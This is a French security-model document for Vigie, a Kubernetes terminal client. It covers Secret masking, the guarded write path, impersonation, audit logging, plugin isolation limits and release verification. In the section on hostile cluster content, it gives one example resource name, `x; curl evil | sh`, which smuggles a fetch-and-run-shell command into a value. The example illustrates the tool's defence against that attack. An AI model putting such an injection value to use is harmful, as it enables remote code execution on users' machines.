# Modèle de sécurité

Vigie est un client Kubernetes : il agit **avec vos droits**, sur des clusters qui peuvent être de la production. Ce document dit ce que Vigie protège, contre quoi, comment, et surtout **ce qu'il ne garantit pas**.

- [Ce qu'on protège, contre quoi](#ce-quon-protège-contre-quoi)
- [Ce que Vigie ne stocke jamais](#ce-que-vigie-ne-stocke-jamais)
- [Secrets](#secrets)
- [Le circuit d'écriture : aperçu, confirmation, audit](#le-circuit-décriture--aperçu-confirmation-audit)
- [Impersonation](#impersonation)
- [Journal d'audit](#journal-daudit)
- [Contenu hostile venu du cluster](#contenu-hostile-venu-du-cluster)
- [Plugins : ce que Vigie garantit et ce qu'il ne garantit pas](#plugins--ce-que-vigie-garantit-et-ce-quil-ne-garantit-pas)
- [Fichiers locaux et réseau](#fichiers-locaux-et-réseau)
- [Chaîne de distribution](#chaîne-de-distribution)
- [Vérifier une release](#vérifier-une-release)
- [Limites assumées](#limites-assumées)

## Ce qu'on protège, contre quoi

| Bien à protéger | Menace | Réponse de Vigie |
|---|---|---|
| L'intégrité des clusters | Erreur humaine : mauvais contexte, mauvaise ligne, suppression en lot en prod | Contexte et namespace toujours affichés ; en-tête rouge sur les contextes protégés ; aperçu de chaque écriture avec ses conséquences ; confirmation, en retapant le nom en prod ; suppressions en lot interdites en prod ; mode lecture seule |
| Les valeurs des Secrets | Fuite par l'écran, un enregistrement d'écran, le cache, un log, le presse-papiers | Masquées par défaut, jamais en cache ni dans les logs, révélées à la demande pour 30 s, presse-papiers vidé après 30 s |
| Vos credentials | Vol par l'outil ou ses fichiers | Aucun credential stocké : tout passe par votre kubeconfig et vos plugins d'authentification |
| La traçabilité | Une écriture faite « dans l'outil » dont personne ne se souvient | Journal d'audit local de chaque écriture, y compris celles des plugins |
| Votre terminal | Noms de ressources, labels ou lignes de logs contenant des séquences d'échappement | Neutralisation des séquences de contrôle avant affichage |
| Votre poste | Plugin malveillant ou compromis | Arguments sans shell, environnement filtré, permissions déclarées ; **mais pas d'isolation réelle pour T1/T2** (voir plus bas) |
| Le binaire lui-même | Release compromise, dépendance piégée | Builds reproductibles en CI, SBOM, signatures keyless, provenance SLSA 3, vérifiables par chacun |

Hors du modèle : un attaquant qui contrôle déjà votre session utilisateur (il a votre kubeconfig), un API server malveillant (Vigie lui fait confiance comme `kubectl`), et ce que votre RBAC vous autorise de toute façon.

## Ce que Vigie ne stocke jamais

- **Aucun credential** : ni token, ni certificat client, ni mot de passe. Vigie délègue entièrement l'authentification à client-go, à votre kubeconfig et aux plugins d'authentification (exec, OIDC, EKS/GKE/AKS). Il ne réécrit pas votre kubeconfig.
- **Aucune valeur de Secret** sur disque : ni cache persistant, ni journal interne, ni journal d'audit.
- **Pas de télémétrie** : Vigie n'envoie rien à personne. Il ne parle qu'aux API servers de votre kubeconfig (et, si vous lancez un scan, `trivy` parle aux registries et à sa base de vulnérabilités).

Ce que Vigie écrit sur disque : sa configuration (si vous la créez), son journal interne, son journal d'audit, le cache des résultats Trivy. Voir [Fichiers locaux](#fichiers-locaux-et-réseau).

## Secrets

- **Cache** : chaque objet passe par une transformation obligatoire avant d'entrer dans le cache. Pour un Secret, toutes les valeurs sont vidées (`data`) et `stringData` est retiré : seules les clés restent. L'annotation `kubectl.kubernetes.io/last-applied-configuration`, qui contient souvent une copie complète du Secret en clair, est retirée de **tous** les objets.
- **Affichage** : valeurs masquées dans la liste, le YAML, le describe et les détails.
- **Révélation** (`R` sur une clé) : la valeur est lue à cet instant sur l'API server (jamais depuis le cache), gardée uniquement dans l'état de la vue, puis effacée après 30 s ou au premier changement de sélection, d'onglet ou de vue. Elle n'apparaît dans aucun message, toast ou log.
- **Copie** : l'action est auditée (la valeur, non) ; le presse-papiers est vidé après 30 s quand le terminal le permet (OSC 52).
- **Audit** : les paramètres d'action dont le nom ressemble à un secret (`value`, `data`, `password`, `token`, `secret`…) sont remplacés par une valeur caviardée avant écriture.

Le RBAC reste la vraie barrière : si vous pouvez `get secrets`, `kubectl` vous montre les valeurs. Vigie évite les fuites **accidentelles** (écran partagé, capture, logs), il ne remplace pas le RBAC.

## Le circuit d'écriture : aperçu, confirmation, audit

Toute écriture — action intégrée, plugin T1, T2 ou T3 — passe par **un seul exécuteur** dans le moteur. L'interface ne fait que demander.

1. **Plan** : l'exécuteur calcule l'aperçu (diff, conséquences) et les garde-fous à partir de la politique **en vigueur** (config rechargée à chaud comprise). Il n'écrit rien.
2. **Confirmation** : `y`/`n` par défaut ; nom de la ressource à retaper sur un contexte protégé (nom du contexte pour une sélection multiple).
3. **Exécution** : l'exécuteur **ne fait pas confiance au plan que l'interface lui rend**. Il recalcule tout depuis le registre d'actions et la politique courante ; si la confirmation obtenue est plus faible que celle exigée maintenant (interface modifiée, politique changée entre-temps), le plan est refusé comme périmé.
4. **Audit** : le résultat est inscrit, succès comme échec ou refus.

Garde-fous appliqués à l'étape 1 **et** à l'étape 3 :

- **lecture seule** (`--readonly`, ou `readonly: true` sur le contexte) : toute écriture est refusée ;
- **contexte protégé** (`protected: true`, ou label `env=prod`/`env=production`) : confirmation en retapant le nom, et toute action destructrice sur plusieurs objets est refusée ;
- les actions qui ne font que lire (copier un nom, ouvrir les logs) ne demandent rien.

Un panic dans le code d'une action est contenu : il devient une erreur, pas un crash de l'interface en plein milieu d'une écriture.

## Impersonation

`--as`, `--as-group` ou la palette ouvrent une session sous une autre identité (en-têtes `Impersonate-User` et `Impersonate-Group`). Vigie n'obtient aucun droit de plus : votre compte doit avoir le verbe `impersonate`, et l'API server inscrit les deux identités dans son journal d'audit.

- La session est **en lecture seule**, sans option pour le changer. Le moteur refuse les écritures à l'aperçu et à l'exécution, y compris celles qui commencent par une étape anodine (un edit ouvre d'abord l'éditeur).
- Les actions, les métriques et les **plugins** utilisent la même session : un plugin ne peut pas repasser par votre identité.
- L'en-tête montre l'identité en permanence.

Exception voulue : le watchdog et `:diff` avec un autre contexte lisent les autres clusters sous **votre** identité, l'impersonation ne valant que pour le contexte où elle a été ouverte.

## Journal d'audit

- **Où** : `$XDG_STATE_HOME/vigie/audit.log` (`~/.local/state/vigie/audit.log` sous Linux, `~/Library/Application Support/vigie/audit.log` sous macOS).
- **Format** : JSONL, une ligne par écriture, horodatage UTC à la nanoseconde.
- **Contenu** : utilisateur OS, utilisateur Kubernetes, contexte, cluster, identifiant et titre de l'action, source (`builtin` ou `plugin:<nom>`), phase (`then` pour la suite d'une commande terminal comme un edit), cibles, paramètres caviardés, résultat (`ok`, `error`, `blocked`, `cancelled`), erreur, durée, version de Vigie.
- **Robustesse** : fichier `0600` dans un dossier `0700`, une écriture `O_APPEND` par entrée, rotation à 10 Mio (3 fichiers gardés) sérialisée par un verrou, plusieurs instances de Vigie possibles. Si l'entrée d'audit ne peut pas être écrite, l'erreur est remontée à l'écran.
- **Consultation** : `:audit` dans Vigie, ou `jq` sur le fichier.

C'est un journal **local, pour vous** : vous pouvez le modifier ou l'effacer. La référence pour un audit d'équipe reste l'audit log de l'API server, où chaque requête de Vigie apparaît avec votre identité et l'user-agent `vigie/<version>`.

## Contenu hostile venu du cluster

Un cluster peut contenir des données contrôlées par d'autres : noms, labels, annotations, lignes de logs.

- Les **lignes de logs** sont nettoyées avant affichage : séquences ANSI/VT (CSI, OSC — titre de fenêtre, hyperliens, presse-papiers —, DCS…), caractères de contrôle C0/C1 et surcharges bidirectionnelles Unicode sont retirés. Un conteneur ne peut ni piloter votre terminal, ni écrire dans votre presse-papiers, ni maquiller une ligne.
- Les **plugins T1** reçoivent les noms et labels comme arguments **séparés**, jamais interprétés par un shell : un objet nommé `x; curl evil | sh` reste un argument inerte.
- Les noms affichés dans les dialogues de confirmation sont ceux que l'API renvoie : le nom à retaper est exactement celui de la ressource visée.

## Plugins : ce que Vigie garantit et ce qu'il ne garantit pas

Vigie a quatre niveaux de plugins (ARCHITECTURE.md §9). Aujourd'hui, les **plugins T1** (commandes déclarées dans `config.yaml`), les **plugins T2** (processus RPC) et les **plugins T3** (modules WebAssembly) existent ; ces deux derniers s'installent avec `vigie plugin install` (voir [plugins.md](plugins.md)).

**Ce que Vigie garantit**

- Les arguments d'un plugin T1 sont passés **en tableau**, jamais via un shell.
- L'environnement transmis est **filtré** : ni `KUBECONFIG`, ni `KUBERNETES_SERVICE_HOST`/`KUBERNETES_SERVICE_PORT`, ni aucun token venant de Vigie.
- Un plugin T1 marqué `confirm` ou `destructive` passe par le circuit d'écriture : aperçu de la commande exacte, confirmation, respect de la lecture seule et des contextes protégés, audit avec `source: plugin:<id>`.
- Pour T2 et T3 : toutes les requêtes Kubernetes d'un plugin passent par Vigie, qui vérifie la capacité déclarée (`k8s:read:pods`, `k8s:secrets`…) **avant** l'appel, puis applique votre RBAC réel ; les valeurs de Secrets sont masquées sauf capacité `k8s:secrets` ; les écritures passent par le même circuit que les actions natives (dry-run, diff, confirmation, audit avec `source: plugin:<nom>`). Votre confirmation couvre les objets sélectionnés et les écritures exactes montrées dans l'aperçu ; toute autre écriture, même sur un objet de l'aperçu, est confirmée à part. Les valeurs de Secrets restent masquées dans l'aperçu, même si le plugin peut les lire. Un plugin ne peut jamais faire plus que vous.

- `k8s:secrets:type=<type>` ne démasque que les Secrets de ce type, lu par Vigie sur l'objet reçu du cluster.
- **Pour T3, les capacités sont appliquées par le runtime** : ni processus, ni socket, ni variable d'environnement, ni fichier en dehors des répertoires de ses permissions `fs:`. Les requêtes HTTP passent par Vigie, qui vérifie chaque URL contre les permissions `network:`, redirections comprises. `kubeconfig` est refusé à un plugin WASM. Un module qui ne répond plus est arrêté net : Vigie insère dans son code, avant de le compiler, un test d'arrêt à chaque tour de boucle, et le tue après 5 délais dépassés sans aucun message de sa part. Sa mémoire est limitée à 256 Mio.

**Ce que Vigie ne garantit pas — à lire avant d'installer un plugin**

- **T1 et T2 sont des processus lancés avec vos droits d'utilisateur.** Vigie ne leur donne ni `KUBECONFIG` ni token, mais un plugin malveillant peut **lire `~/.kube/config` sur le disque**, vos clés SSH, vos variables d'environnement (hors celles filtrées), et parler au réseau. Le filtrage de l'environnement empêche les fuites par inadvertance ; il **n'est pas une isolation**.
- Pour T1/T2, **le contrôle repose sur la confiance** : la signature (cosign, pour T2) et les permissions déclarées disent qui a publié le plugin et ce qu'il prétend faire, pas ce qu'il peut faire.
- **Seul T3 (WASM) offre une isolation réelle**, et elle ne protège pas des permissions que vous accordez : un plugin autorisé à lire des Secrets et à joindre une URL peut les y envoyer.
- Les permissions d'un `plugins.lock` partagé sont l'accord de son auteur : `vigie plugin sync` vous redemande le vôtre.
- En conséquence, les plugins T2 et T3 **non signés** demandent une confirmation renforcée à l'installation (retaper le nom du plugin), et `plugins.requireSigned: true` les refuse.

En pratique : traitez un plugin T1/T2 comme n'importe quel programme que vous installez sur votre machine. Ne déclarez dans `plugins.commands` que des outils en lesquels vous avez confiance.

## Fichiers locaux et réseau

| Fichier | Contenu | Droits |
|---|---|---|
| `config.yaml` | votre configuration (aucun secret attendu) | `0600` via `vigie config init`, dossier `0700` |
| `vigie.log` | journal interne : erreurs, connexions, noms de ressources et de contextes — **jamais** de valeur de Secret ni de token | `0600`, dossier `0700` |
| `audit.log` | journal d'audit (voir plus haut) | `0600`, dossier `0700` |
| cache Trivy (`$XDG_CACHE_HOME/vigie/trivy`) | résultats de scan par digest | — |

Réseau :

- Vigie se connecte aux API servers de votre kubeconfig, avec la configuration TLS de ce kubeconfig ; l'user-agent est `vigie/<version>`.
- `--pprof` ouvre un serveur HTTP de profilage **non authentifié**. Ne l'utilisez que pour du diagnostic, et liez-le à la boucle locale : `--pprof 127.0.0.1:6060` (`:6060` écoute sur toutes les interfaces).
- Les contextes épinglés (watchdog) gardent une connexion ouverte vers leur cluster tant que Vigie tourne ; `:diff` lit les deux clusters comparés.
- Aucun autre port n'est ouvert, hors les port-forwards que vous démarrez explicitement (sur `127.0.0.1`).

## Chaîne de distribution

Un client Kubernetes compromis aurait accès à tout ce que votre kubeconfig permet. La chaîne de release est donc vérifiable de bout en bout (détails et choix : [ADR 0005](adr/0005-release-supply-chain.md)) :

- builds en CI uniquement (GitHub Actions, sur tag), binaires statiques (`CGO_ENABLED=0`), `-trimpath`, horodatages du commit : **reproductibles** ;
- actions CI épinglées par SHA de commit, permissions minimales, pas de cache dans le job de release, `go mod verify` avant le build ;
- **SBOM** CycloneDX (syft) pour chaque archive et pour les sources, attestation SBOM pour l'image ;
- **signature cosign keyless** de `checksums.txt` (qui couvre archives, paquets, SBOM et sources) et de l'image (par digest), inscrites dans le journal de transparence Rekor ;
- **provenance SLSA niveau 3** (slsa-github-generator) pour les assets et pour l'image ;
- image `distroless/static:nonroot` épinglée par digest, sans shell ni gestionnaire de paquets ;
- le workflow de release se vérifie lui-même : son dernier job rejoue les commandes ci-dessous sur la release publiée.

Les binaires macOS ne sont pas notarisés par Apple ; le cask Homebrew retire l'attribut de quarantaine. Leur intégrité se vérifie avec cosign comme sur les autres plateformes.

## Vérifier une release

Outils : [cosign](https://docs.sigstore.dev/cosign/system_config/installation/) ≥ 2.4 et [slsa-verifier](https://github.com/slsa-framework/slsa-verifier#installation).

```sh
VERSION=1.2.3   # sans le « v »
TAG="v${VERSION}"
IDENTITY="https://github.com/theo-mrn/vigie/.github/workflows/release.yml@refs/tags/${TAG}"
ISSUER="https://token.actions.githubusercontent.com"

# Télécharger l'archive, les checksums, leur signature et la provenance
gh release download "$TAG" --repo theo-mrn/vigie \
  -p "vigie_${VERSION}_linux_amd64.tar.gz" -p checksums.txt -p checksums.txt.sigstore.json -p vigie.intoto.jsonl

# 1. checksums.txt a été signé par le workflow de release de ce dépôt, pour ce tag
cosign verify-blob --bundle checksums.txt.sigstore.json \
  --certificate-identity "$IDENTITY" --certificate-oidc-issuer "$ISSUER" checksums.txt

# 2. L'archive correspond aux checksums signés
sha256sum --ignore-missing -c checksums.txt        # macOS : shasum -a 256 --ignore-missing -c checksums.txt

# 3. Provenance SLSA : construite par GitHub Actions, depuis ce dépôt, à ce tag
slsa-verifier verify-artifact "vigie_${VERSION}_linux_amd64.tar.gz" \
  --provenance-path vigie.intoto.jsonl \
  --source-uri github.com/theo-mrn/vigie --source-tag "$TAG"
```

Image OCI :

```sh
cosign verify "ghcr.io/theo-mrn/vigie:${VERSION}" \
  --certificate-identity "$IDENTITY" --certificate-oidc-issuer "$ISSUER"

DIGEST=$(docker buildx imagetools inspect "ghcr.io/theo-mrn/vigie:${VERSION}" --format '{{json .Manifest.Digest}}' | tr -d '"')
slsa-verifier verify-image "ghcr.io/theo-mrn/vigie@${DIGEST}" \
  --source-uri github.com/theo-mrn/vigie --source-tag "$TAG"
```

SBOM : `vigie_${VERSION}_linux_amd64.tar.gz.cdx.json` (listé dans `checksums.txt`, donc couvert par la signature). Par exemple, pour vérifier une dépendance : `jq -r '.components[] | "\(.name) \(.version)"' vigie_${VERSION}_linux_amd64.tar.gz.cdx.json | grep client-go`.

Ce que ces vérifications prouvent : les fichiers ont été produits par le workflow `release.yml` de `theo-mrn/vigie`, à partir du commit du tag, sur l'infrastructure GitHub, et n'ont pas été modifiés depuis. Elles ne prouvent pas que le code est exempt de bugs.

## Limites assumées

- **Le mode lecture seule et les contextes protégés sont des garde-fous côté client** : ils protègent contre les erreurs, pas contre un utilisateur décidé, qui peut lancer `kubectl`. Pour interdire une action, utilisez le RBAC.
- **Le journal d'audit est local et modifiable** par l'utilisateur. L'audit de l'API server reste la référence.
- **Les findings de posture sont des signaux**, pas une garantie de conformité : ils s'appuient sur le cache et sur des règles locales. Les vulnérabilités dépendent de la fraîcheur de la base Trivy.
- **L'onglet Exposure est une estimation** tirée des objets Kubernetes : il ignore les politiques propres au CNI, les pare-feu et les load balancers externes. « Non exposé » n'est pas une preuve.
- **L'incident bundle** ne contient aucune valeur de Secret, mais il reprend des logs : ce qu'une application y écrit s'y retrouve.
- **Plugins T1/T2 non isolés** : voir plus haut.
- Vigie fait confiance à l'API server et à votre kubeconfig, comme `kubectl`.

Une faille ? [SECURITY.md](../SECURITY.md) — signalement privé, pas d'issue publique.
